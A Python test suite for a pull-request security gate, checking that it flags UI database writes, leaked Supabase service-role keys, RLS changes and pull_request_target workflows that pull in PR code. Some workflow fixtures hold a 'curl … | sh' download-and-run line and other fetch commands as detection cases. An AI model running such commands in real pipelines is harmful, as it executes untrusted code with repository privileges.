    def test_backtick_method_and_beacon_route_full(self):
        for line in ["fetch(u, { method: `DELETE` });", "navigator.sendBeacon(u, b);"]:
            with self.subTest(line=line):
                _, _, res = self.repo({"src/lib/a.ts": "export {}\n"}).pr({"src/lib/a.ts": line + "\n"}).run()
                self.assertEqual(res["tier"], "full")

    def test_write_spellings_in_ui_fail(self):
        cases = {"chain": "await supabase\n  .from(\"defects\")\n  .insert(row);\n",
                 "backtick": "fetch(u, { method: `DELETE` });\n",
                 "beacon": "navigator.sendBeacon(u, b);\n"}
        for name, text in cases.items():
            with self.subTest(name=name):
                r = self.repo({"app/defect-log/_components/x.tsx": "export {}\n"}).pr(
                    {"app/defect-log/_components/x.tsx": text})
                code, _, res = r.run()
                self.assertEqual(code, 1)
                self.assertIn("FAIL", status_of(res, "PM1"))

    def test_new_single_quoted_key_needs_claude_md_and_routes_full(self):
        r = self.repo({"src/lib/settings/a.ts": "export {}\n", "CLAUDE.md": "keys\n"}).pr(
            {"src/lib/settings/a.ts": "export const ZZ_KEY = 'pace-zz-notes-v1';\n"})
        _, out, res = r.run()
        self.assertIn("FAIL", status_of(res, "L-049"))
        md = (Path(r._td.name) / "out" / "sdqg-summary.md").read_text()
        self.assertIn("pace-[a-z0-9-]+-v[0-9]+", md, "the router's storage-key regex fired on a single-quoted key")

    def test_rename_in_one_file_is_flagged_when_old_key_lives_elsewhere(self):
        r = self.repo({"src/lib/storage/storage.ts": 'const K = "pace-board-v1";\n',
                       "src/lib/settings/app-mode.ts": 'const OLD = "pace-board-v1";\n',
                       "CLAUDE.md": "pace-board-v1\n"}).pr(
            {"src/lib/storage/storage.ts": 'const K = "pace-board-v2";\n',
             "CLAUDE.md": "pace-board-v1\npace-board-v2\n"})
        _, _, res = r.run()
        self.assertIn("REVIEW", status_of(res, "D2.6"))

    def bundle_with(self, text: str) -> Path:
        d = Path(tempfile.mkdtemp())
        (d / "a.js").write_text(text, encoding="utf-8")
        self.addCleanup(lambda: ((d / "a.js").unlink(), d.rmdir()))
        return d

    @staticmethod
    def jwt(role: str) -> str:
        import base64
        enc = lambda o: base64.urlsafe_b64encode(json.dumps(o).encode()).decode().rstrip("=")
        return enc({"alg": "HS256"}) + "." + enc({"iss": "supabase", "role": role}) + "." + "x" * 20

    def test_bundle_secret_shapes(self):
        cases = [(self.jwt("service" + "_role"), "FAIL"), (self.jwt("anon"), "PASS"),
                 ("sb_" + "secret_" + "abcdefgh1234", "FAIL")]
        for text, want in cases:
            with self.subTest(want=want):
                res = sc.check_bundle(self.bundle_with(f'var k="{text}";'), True)
                self.assertEqual(res[0].status, want)

    def test_secret_env_read_in_app_code(self):
        name = "SUPABASE_" + "SERVICE_ROLE_KEY"
        r = self.repo({"src/lib/a.ts": "export {}\n", "app/api/x/route.ts": "export {}\n",
                       "app/b/route.ts": "export {}\n", "src/lib/c.ts": "export {}\n"}).pr(
            {"src/lib/a.ts": f"export const k = process.env.{name};\n",
             "app/api/x/route.ts": f"const k = process.env.{name};\n",
             "app/b/route.ts": f"const {{ {name} }} = process.env;\n",
             "src/lib/c.ts": f"// process.env.{name} lives on the server\n"})
        _, out, res = r.run()
        self.assertIn("FAIL", status_of(res, "D2.5"))
        self.assertIn("REVIEW", status_of(res, "D2.5"))
        ev = " ".join(e for x in res["results"] if "D2.5" in x["rules"] for e in x.get("evidence", []))
        self.assertIn("src/lib/a.ts", ev)
        self.assertIn("app/b/route.ts", ev)
        self.assertNotIn("src/lib/c.ts", ev)

    def test_commenting_code_out_is_not_light(self):
        r = self.repo({"lib/a.ts": "guard();\n"}).pr({"lib/a.ts": "/*\nguard();\n*/\n"})
        _, _, res = r.run()
        self.assertNotEqual(res["tier"], "light")

    def test_removed_code_with_added_comment_is_not_light(self):
        r = self.repo({"lib/a.ts": "guard();\nrest();\n"}).pr({"lib/a.ts": "// guard moved\nrest();\n"})
        _, _, res = r.run()
        self.assertNotEqual(res["tier"], "light")

    def test_regate_label_only_adds_modules(self):
        files = {"lib/a.mjs": "a\n"}
        _, _, plain = self.repo(files).pr({"lib/a.mjs": "b\n"}).run()
        _, _, labelled = self.repo(files).pr({"lib/a.mjs": "b\n"}).run("--label", "sdqg:regate")
        self.assertTrue(set(plain["modules"]) <= set(labelled["modules"]),
                        set(plain["modules"]) - set(labelled["modules"]))
        self.assertIn("trigger/P-github-review.md", labelled["modules"])
        self.assertIn("trigger/L-regate.md", labelled["modules"])

    def test_gates_step_drops_the_runner_files_before_pr_code_runs(self):
        wf = (HERE.parents[2] / ".github" / "workflows" / "sdqg.yml").read_text(encoding="utf-8")
        unset = wf.find("unset GITHUB_STEP_SUMMARY GITHUB_OUTPUT GITHUB_ENV GITHUB_PATH")
        self.assertGreater(unset, 0)
        self.assertLess(unset, wf.find("npm ci >"))



class SdqgReviewRound2Tests(Base):
    """Findings BT68-F10 to F12 from the SD-QG re-gate of PR 68."""

    def test_url_and_regex_literals_do_not_hide_a_write(self):
        lines = ['<p>See https://fleet.example <button onClick={()=>fetch(u,{method:"DELETE"})}>x</button></p>',
                 'const re=/a\\/*/; export const s=(u:string)=>fetch(u,{method:"POST"});',
                 "const re = /[//]/; fetch('/api/x', { method: 'POST' });",
                 '<Img src={a} /><a href="/x">x</a><a href="//cdn.example/y">y</a><button onClick={()=>fetch(u,{method:"POST"})}/>',
                 '<Img src={a} /><input accept="image/*" /><button onClick={()=>fetch(u,{method:"POST"})}/>',
                 'i++ / 2, s = "a/b//c"; fetch(u,{method:"POST"});',
                 'const v = myreturn / 2, s = "a//b"; fetch(u,{method:"POST"});']
        for line in lines:
            with self.subTest(line=line):
                r = self.repo({"app/x.tsx": "export {}\n"}).pr({"app/x.tsx": line + "\n"})
                code, _, res = r.run()
                self.assertEqual(code, 1)
                self.assertIn("FAIL", status_of(res, "PM1"))

    def test_commented_write_and_division_still_read_as_comments(self):
        import sdqg_check as sc
        self.assertEqual(sc._comment_spans("const x = a / b; // old"), [(17, 23)])
        r = self.repo({"app/x.tsx": "export {}\n"}).pr({"app/x.tsx": '// old: fetch(u,{method:"POST"})\n'})
        _, _, res = r.run()
        self.assertNotIn("FAIL", status_of(res, "PM1"))
        self.assertIn("REVIEW", status_of(res, "PM1"))

    def test_closing_star_slash_is_not_a_regex(self):
        import sdqg_check as sc
        line = "end of an old note. */}{/* a new note */}"
        self.assertEqual(sc._comment_spans(line), [(24, 40)])

    def test_html_comment_is_a_comment(self):
        import sdqg_check as sc
        self.assertEqual(sc._comment_spans("<div><!-- note --></div>"), [(5, 18)])

    def test_policy_and_rls_changes_are_review(self):
        cases = ["alter policy p on t using (true);\n",
                 "alter\n  policy p on t\n  using (true);\n",
                 "alter table t disable row level security;\n"]
        for text in cases:
            with self.subTest(text=text):
                r = self.repo({"supabase/migrations/1.sql": "select 1;\n"}).pr(
                    {"supabase/migrations/1.sql": "select 1;\n" + text})
                _, out, res = r.run()
                self.assertIn("REVIEW", status_of(res, "D2.5"))
                self.assertIn("policy or RLS changed", out + json.dumps(res))

    def test_e2e_path_loads_c3(self):
        r = self.repo({"tests/e2e/x.ts": "export {}\n"}).pr({"tests/e2e/x.ts": "export const a = 1;\n"})
        _, _, res = r.run()
        self.assertTrue(any("C3-browser-guard" in m for m in res["modules"]))

    def test_long_importer_list_is_capped(self):
        files = {"src/components/widget.tsx": "export const W = 1;\n"}
        files.update({f"app/p{i}.tsx": "import { W } from '../src/components/widget';\n" for i in range(41)})
        r = self.repo(files).pr({"src/components/widget.tsx": "export const W = 2;\n"})
        _, out, res = r.run()
        text = out + json.dumps(res)
        self.assertIn("imported by 41 files", text)
        self.assertIn("and 1 more (the AI finds them with git grep)", text)
        self.assertIn("app/p39.tsx", text)



class CodeRabbitBf6Tests(Base):
    """CodeRabbit's review of 54be255 on PR 68."""

    def test_every_secret_name_in_a_destructure_is_checked(self):
        r = self.repo({"app/api/x/route.ts": "export {}\n"}).pr({"app/api/x/route.ts":
            "const { SUPABASE_SERVICE_ROLE_KEY, NEXT_PUBLIC_SUPABASE_SERVICE_ROLE_KEY } = process.env;\n"})
        _, _, res = r.run()
        self.assertIn("FAIL", status_of(res, "D2.5"))
        self.assertIn("REVIEW", status_of(res, "D2.5"))

    def pm1(self, text):
        r = self.repo({"app/x.tsx": "export {}\n"}).pr({"app/x.tsx": text})
        return status_of(r.run()[2], "PM1")

    def test_set_delete_beside_a_query_is_review(self):
        st = self.pm1('const seen = new Set<string>();\nconst { data } = await supabase.from("items").select("*");\n'
                      'seen.delete(id);\n')
        self.assertNotIn("FAIL", st)
        self.assertIn("REVIEW", st)

    def test_set_declared_in_unchanged_code_is_review(self):
        r = self.repo({"app/x.tsx": "const seen = new Map();\nexport {}\n"}).pr(
            {"app/x.tsx": 'const seen = new Map();\nexport {}\nawait supabase.from("t").select("*");\nseen.delete(id);\n'})
        st = status_of(r.run()[2], "PM1")
        self.assertNotIn("FAIL", st)

    def test_unknown_receiver_beside_a_query_still_fails(self):
        for text in ['const { data } = await supabase.from("items").select("*");\nseen.delete(id);\n',
                     'const q = supabase.from("t");\nawait q.delete().eq("id", id);\n',
                     'const db = createClient(u, k);\nawait db.from(TABLE).delete();\n',
                     'await supabase.from("t").select("*", { count: "exact" }).delete();\n']:
            with self.subTest(text=text):
                self.assertIn("FAIL", self.pm1(text))

    def test_template_and_unclear_lines_do_not_hide_a_write(self):
        for text in ['const m = `ok ${await supabase.from("t").delete().eq("id", id)}`;\n',
                     'const m = `${navigator.sendBeacon("/api/x", b)}`;\n',
                     'const pat = `src/**\n/*.tsx`\nawait supabase.from("t").delete().eq("id", id)\n',
                     '<p>Match /* globs</p>\nawait supabase.from("t").delete().eq("id", id)\n',
                     "s.match(/(')/) && await supabase.from('t').delete().eq('id', \"x'\")\n"]:
            with self.subTest(text=text):
                self.assertIn("FAIL", self.pm1(text))

    def test_more_write_escapes_fail(self):
        for text in ['<p>Use: "</p><button onClick={() => fetch(u, { method: "POST" })}>Save</button><p>"</p>\n',
                     'const help = `\n/* globs\n`; fetch(u, { method: "POST" }); const end = "*/";\n',
                     'let q = new Set();\nq = supabase.from("t");\nawait q.delete().eq("id", id);\n',
                     'const seen = new Set();\nconst f = (seen) => seen.delete(1);\nsupabase.from("t").select("*");\n',
                     'fetch(u, { "method": "POST" });\n',
                     'await axios.post(u, body);\n',
                     'import { db } from "@/lib/db";\nawait db.from(TABLE).insert(row);\n']:
            with self.subTest(text=text):
                self.assertIn("FAIL", self.pm1(text))

    def test_block_comment_does_not_carry_across_a_gap(self):
        r = self.repo({"app/x.tsx": "a\nkeep\nb\n"}).pr(
            {"app/x.tsx": '/* note\nkeep\nfetch(u, { method: "POST" }); */\n'})
        self.assertIn("FAIL", status_of(r.run()[2], "PM1"))

    def test_database_chains_still_fail(self):
        for text in ['await supabase.from("items").insert(row);\n',
                     'await supabase\n  .from("defects")\n  .update({ a: 1 })\n  .eq("id", id);\n',
                     'await supabase.from(`t_${env}`).delete().eq("id", id);\n',
                     '<button onClick={() => supabase.from("t").insert(r)}>x</button>\n']:
            with self.subTest(text=text):
                self.assertIn("FAIL", self.pm1(text))

    def test_method_in_a_block_comment_or_string_is_review(self):
        for text in ['/*\n * The server example uses\n * fetch(u, { method: "POST" })\n */\n',
                     "const doc = \"call it with method: 'POST'\";\n"]:
            with self.subTest(text=text):
                st = self.pm1(text)
                self.assertNotIn("FAIL", st)
                self.assertIn("REVIEW", st)

    def test_apostrophe_in_jsx_text_does_not_hide_a_write(self):
        st = self.pm1("<p>Don't go, it won't take long</p><button onClick={()=>fetch(u,{method:\"POST\"})}>x</button>\n")
        self.assertIn("FAIL", st)

    def test_code_after_a_closed_block_comment_still_counts(self):
        self.assertIn("FAIL", self.pm1('/*\n note\n*/ fetch(u, { method: "POST" });\n'))

    def wf(self, steps):
        return ("on: pull_request_target\npermissions:\n  contents: read\njobs:\n  a:\n    runs-on: ubuntu-24.04\n"
                "    steps:\n" + steps)

    def test_base_checkout_with_pr_number_still_fails(self):
        # Kept strict on purpose: no list of safe steps proves a run line never fetches the PR.
        steps = ("      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.base.sha }}\n"
                 "      - run: gh pr edit ${{ github.event.number }} --add-label x\n")
        code, _, res = self.repo().pr({".github/workflows/x.yml": self.wf(steps)}).run()
        self.assertIn("FAIL", status_of(res, "SEC10"))

    def test_number_with_a_hand_fetch_or_other_ref_fails(self):
        for steps in ["      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.ref }}x\n"
                      "      - run: echo ${{ github.event.number }}\n",
                      "      - env:\n          N: ${{ github.event.number }}\n        run: git fetch origin pull/$N/head && npm ci\n",
                      "      - uses: actions/checkout@v4\n        with:\n          ref: ${{ env.PR_REF }}\n"
                      "      - run: echo ${{ github.event.number }}\n"]:
            with self.subTest(steps=steps):
                code, _, res = self.repo().pr({".github/workflows/x.yml": self.wf(steps)}).run()
                self.assertEqual(code, 1)
                self.assertIn("FAIL", status_of(res, "SEC10"))

    def test_other_ways_to_bring_in_pr_code_fail(self):
        env = "      - env:\n          PR: ${{ github.event.pull_request.number }}\n"
        co = "      - uses: actions/checkout@v4\n"
        for steps in [co + env + "        run: git -C . fetch origin pull/$PR/head:pr && npm test\n",
                      co + env + "        run: gh pr diff $PR | patch -p1 && npm test\n",
                      co + "      - uses: ./.github/actions/pr-checkout\n        with:\n          number: ${{ github.event.number }}\n",
                      co + "      - uses: someorg/checkout-pr@v1\n        with:\n          pr: ${{ github.event.number }}\n",
                      co + env + "        run: curl -sL https://example.test/$PR | sh\n"]:
            with self.subTest(steps=steps):
                code, _, res = self.repo().pr({".github/workflows/x.yml": self.wf(steps)}).run()
                self.assertEqual(code, 1)
                self.assertIn("FAIL", status_of(res, "SEC10"))

    def test_no_checkout_but_another_way_in_fails(self):
        env = "      - env:\n          N: ${{ github.event.number }}\n"
        for steps in [env + "        run: /usr/bin/gh pr diff $N | patch -p1 && npm test\n",
                      env + "        run: wget2 https://example.test/$N\n"]:
            with self.subTest(steps=steps):
                code, _, res = self.repo().pr({".github/workflows/x.yml": self.wf(steps)}).run()
                self.assertIn("FAIL", status_of(res, "SEC10"))
        wf = ("on: pull_request_target\njobs:\n  a:\n    runs-on: ubuntu-24.04\n"
              "    container: ghcr.io/o/r:pr-${{ github.event.number }}\n    steps:\n      - run: echo hi\n")
        code, _, res = self.repo().pr({".github/workflows/x.yml": wf}).run()
        self.assertIn("FAIL", status_of(res, "SEC10"))

    def test_other_ways_in_without_a_checkout_fail(self):
        env = "      - env:\n          PR: ${{ github.event.pull_request.number }}\n"
        for steps in [env + "        run: git -C . fetch origin pull/$PR/head:pr && npm test\n",
                      "      - uses: ./.github/actions/pr-checkout\n        with:\n          number: ${{ github.event.number }}\n",
                      "      - uses: someorg/checkout-pr@v1\n        with:\n          pr: ${{ github.event.number }}\n",
                      env + "        run: curl -sL https://example.test/$PR | sh\n"]:
            with self.subTest(steps=steps):
                code, _, res = self.repo().pr({".github/workflows/x.yml": self.wf(steps)}).run()
                self.assertIn("FAIL", status_of(res, "SEC10"))

    def test_reusable_workflow_job_with_pr_number_fails(self):
        wf = ("on: pull_request_target\njobs:\n  a:\n    uses: ./.github/workflows/build.yml\n"
              "    with:\n      pr: ${{ github.event.number }}\n")
        code, _, res = self.repo().pr({".github/workflows/x.yml": wf}).run()
        self.assertIn("FAIL", status_of(res, "SEC10"))

    def test_jobs_as_a_list_does_not_crash(self):
        code, _, res = self.repo().pr({".github/workflows/x.yml": "on: push\njobs:\n  - a\n"}).run()
        self.assertTrue(status_of(res, "SEC10"))

    def test_rules_json_says_the_importer_list_is_capped(self):
        rules = (HERE.parent / "rules.json").read_text(encoding="utf-8")
        self.assertNotIn("lists every importer", rules)


class OwnerReview6101618565Tests(Base):
    """The owner's review of bf6cb5e on PR 68 (F13 to F16) and CodeRabbit 4730202064."""

    def pm1(self, text, base="export {}\n"):
        r = self.repo({"app/x.tsx": base}).pr({"app/x.tsx": text})
        return status_of(r.run()[2], "PM1")

    def test_a_quote_inside_a_regex_does_not_hide_a_write(self):
        for text in ['const re = /"/; const s = "a//b"; fetch(u,{method:"POST"});\n',
                     'x = y.replace(/"/g,""); const s = "a//b"; fetch(u,{method:"POST"});\n',
                     "const r = /[\"']/g; const s = \"a//b\"; fetch(u,{method:\"POST\"})\n",
                     'const r = /"/g // note\nfetch(u,{method:"POST"})\n',
                     'return /a\\//.test(s) && fetch(u,{method:"POST"})\n',
                     'arr.map(s => /"/.test(s)); u = "a//b"; fetch(u,{method:"POST"})\n',
                     'if (typeof /"/ === "x") {} u = "a//b"; fetch(u,{method:"POST"})\n',
                     'const n = i++ / 2, s = "/.", t = "a//b"; fetch(u,{method:"POST"})\n',
                     'x = a.b-- / 2; y = "/,"; z = "q//r"; fetch(u,{method:"POST"})\n',
                     'x = [/"/ /* c */; fetch(u,{method:"POST"})\n']:
            with self.subTest(text=text):
                self.assertIn("FAIL", self.pm1(text))

    def test_an_edited_chain_whose_head_is_unchanged_fails(self):
        base = 'export async function f(row) {\n  await supabase\n    .from("t")\n    .select("*");\n}\n'
        head = 'export async function f(row) {\n  await supabase\n    .from("t")\n    .update(row);\n}\n'
        self.assertIn("FAIL", self.pm1(head, base))

    def test_a_property_named_like_a_local_set_still_fails(self):
        for text in ['const items = new Map();\nconst db = createClient(u, k);\nawait db.items.delete();\n',
                     'const items = new Set();\nawait supabase.from("t").select("*");\nawait q().items.delete();\n']:
            with self.subTest(text=text):
                self.assertIn("FAIL", self.pm1(text))
        self.assertNotIn("FAIL", self.pm1('const items = new Map();\nawait supabase.from("t").select("*");\n'
                                          'items.delete(k);\n'))
        pre = 'const items = new Set();\nconst db = createClient(u, k);\n'
        for tail in ['await db ?. items.delete();\n', 'await db. items.delete();\n', 'await db.\n  items.delete();\n',
                     'await db?.\n  items.delete();\n', 'await db./**/items.delete();\n',
                     'function f() { const items = supabase.from("t"); return items.delete(); }\n',
                     'function k(ctx) { const { items } = ctx; return items.delete(); }\n', 'function g({ items }) { return items.delete(); }\n',
                     'const h = async items => items.delete();\n']:
            with self.subTest(tail=tail):
                self.assertIn("FAIL", self.pm1(pre + tail))

    def test_a_comment_or_string_cannot_declare_a_local_set(self):
        for text in ['// const items = new Set();\nconst items = supabase.from("t");\nawait items.delete().eq("id", 1);\n',
                     'const s = "const items = new Set()";\nitems = supabase.from("t");\nawait items.delete();\n',
                     '/*\nconst items = new Set();\n*/\nawait supabase.from("t").select("*");\nitems.delete();\n']:
            for path in ["app/x.tsx", "mcp/server.ts"]:
                with self.subTest(text=text, path=path):
                    r = self.repo({path: "export {}\n"}).pr({path: text})
                    self.assertIn("FAIL", status_of(r.run()[2], "PM3" if path.startswith("mcp") else "PM1"))

    def test_look_alike_names_and_rebinding_fail(self):
        pre = 'const seen = new Set();\n'
        for tail in ['const $seen = supabase.from("t");\nawait $seen.delete().eq("id", 1);\n',
                     'seen = supabase.from("t");\nseen.delete();\n',
                     'window.seen = supabase.from("t");\nseen.delete();\n',
                     'eval("se" + "en = db");\nawait supabase.from("t").select("*");\nseen.delete();\n']:
            with self.subTest(tail=tail):
                self.assertIn("FAIL", self.pm1(pre + tail))
        self.assertIn("FAIL", self.pm1('let seen = new Set();\nseen = supabase.from("t");\nseen.delete();\n'))

    def test_a_far_dot_still_makes_a_property(self):
        text = ('const seen = new Set();\nconst api = createClient(u, k);\nawait api.' + "\n" * 4100 +
                'seen.delete();\n')
        self.assertIn("FAIL", self.pm1(text))

    def test_many_lines_stay_fast(self):
        import time
        text = 'const seen = new Set();\nawait supabase.from("t").select("*");\n' + "seen.delete(i);\n" * 20000
        t0 = time.time()
        self.assertNotIn("FAIL", self.pm1(text))
        self.assertLess(time.time() - t0, 15)

    def test_spaced_and_bracket_writes_fail(self):
        for text in ['await supabase.from("t").delete ().eq("id", 1);\n',
                     'await supabase.from("t").delete\n().eq("id", 1);\n',
                     'await supabase.from("t").\ndelete().eq("id", 1);\n',
                     'await supabase.from("t")["delete"]().eq("id", 1);\n']:
            with self.subTest(text=text):
                self.assertIn("FAIL", self.pm1(text))

    def test_pm3_exempts_a_set_declared_in_unchanged_code(self):
        path = "mcp/server.ts"
        r = self.repo({path: "const seen = new Map();\nexport {}\n"}).pr(
            {path: 'const seen = new Map();\nexport {}\nawait supabase.from("t").select("*");\nseen.delete(id);\n'})
        st = status_of(r.run()[2], "PM3")
        self.assertNotIn("FAIL", st)

    def test_array_from_beside_a_set_delete_is_not_fail(self):
        st = self.pm1('const next = new Set(Array.from("abc"));\nnext.delete(n);\n')
        self.assertNotIn("FAIL", st)

    def env(self, path, text, base="export {}\n"):
        r = self.repo({path: base}).pr({path: text})
        return status_of(r.run()[2], "D2.5")

    def test_a_wrapped_destructure_is_checked(self):
        text = "const {\n  SUPABASE_SERVICE_ROLE_KEY,\n} = process.env;\n"
        self.assertIn("FAIL", self.env("src/lib/admin.ts", text))
        self.assertIn("REVIEW", self.env("app/api/x/route.ts", text))
        self.assertIn("FAIL", self.env("app/api/x/route.ts",
                                       "const {\n  NEXT_PUBLIC_SUPABASE_SERVICE_ROLE_KEY,\n} = process.env;\n"))

    def test_a_server_only_module_is_review(self):
        text = 'import "server-only";\nconst k = process.env.SUPABASE_SERVICE_ROLE_KEY;\n'
        st = self.env("src/lib/admin.ts", text)
        self.assertNotIn("FAIL", st)
        self.assertIn("REVIEW", st)
        self.assertIn("FAIL", self.env("src/lib/admin.ts",
                                       'import "server-only";\nconst k = process.env.NEXT_PUBLIC_SUPABASE_SERVICE_ROLE_KEY;\n'))
        self.assertIn("FAIL", self.env("src/lib/admin.ts",
                                       '// import "server-only";\nconst k = process.env.SUPABASE_SERVICE_ROLE_KEY;\n'))
        for text in ['const doc = `\nimport "server-only";\n`;\nexport const k = process.env.SUPABASE_SERVICE_ROLE_KEY;\n',
                     'export const P = () => (<pre>\n  import "server-only";\n</pre>);\nconst k = process.env.SUPABASE_SERVICE_ROLE_KEY;\n']:
            with self.subTest(text=text):
                self.assertIn("FAIL", self.env("src/lib/admin.tsx", text))

    def test_a_name_added_to_an_unchanged_destructure_is_checked(self):
        base = "const {\n  OTHER,\n} = process.env;\n"
        head = "const {\n  OTHER,\n  SUPABASE_SERVICE_ROLE_KEY,\n} = process.env;\n"
        self.assertIn("FAIL", self.env("src/lib/admin.ts", head, base))


class PriorRunTests(unittest.TestCase):
    def runs(self, runs):
        from unittest import mock
        event = {"pull_request": {"number": 7, "head": {"sha": "h2", "ref": "b", "repo": {"full_name": "o/r"}}}}
        env = {"GITHUB_TOKEN": "t", "GITHUB_WORKFLOW_REF": "o/r/.github/workflows/sdqg.yml@refs/pull/7/merge",
               "GITHUB_REPOSITORY": "o/r"}
        body = io.BytesIO(json.dumps({"workflow_runs": runs}).encode())
        cm = mock.MagicMock()
        cm.__enter__.return_value = body
        with mock.patch.dict(os.environ, env), mock.patch.object(sc.urllib.request, "urlopen", return_value=cm):
            return sc.prior_runs(event)

    def run_row(self, pr, conclusion):
        return {"head_sha": "h1", "status": "completed", "conclusion": conclusion,
                "head_repository": {"full_name": "o/r"}, "pull_requests": [{"number": n} for n in pr]}

    def test_other_prs_failure_is_ignored(self):
        self.assertEqual(self.runs([self.run_row([8], "failure"), self.run_row([7], "success")]), "pass")

    def test_this_prs_failure_counts(self):
        self.assertEqual(self.runs([self.run_row([7], "failure")]), "fail")

    def test_unassociated_failure_is_unknown(self):
        self.assertEqual(self.runs([self.run_row([], "failure")]), "unknown")


if __name__ == "__main__":
    unittest.main()
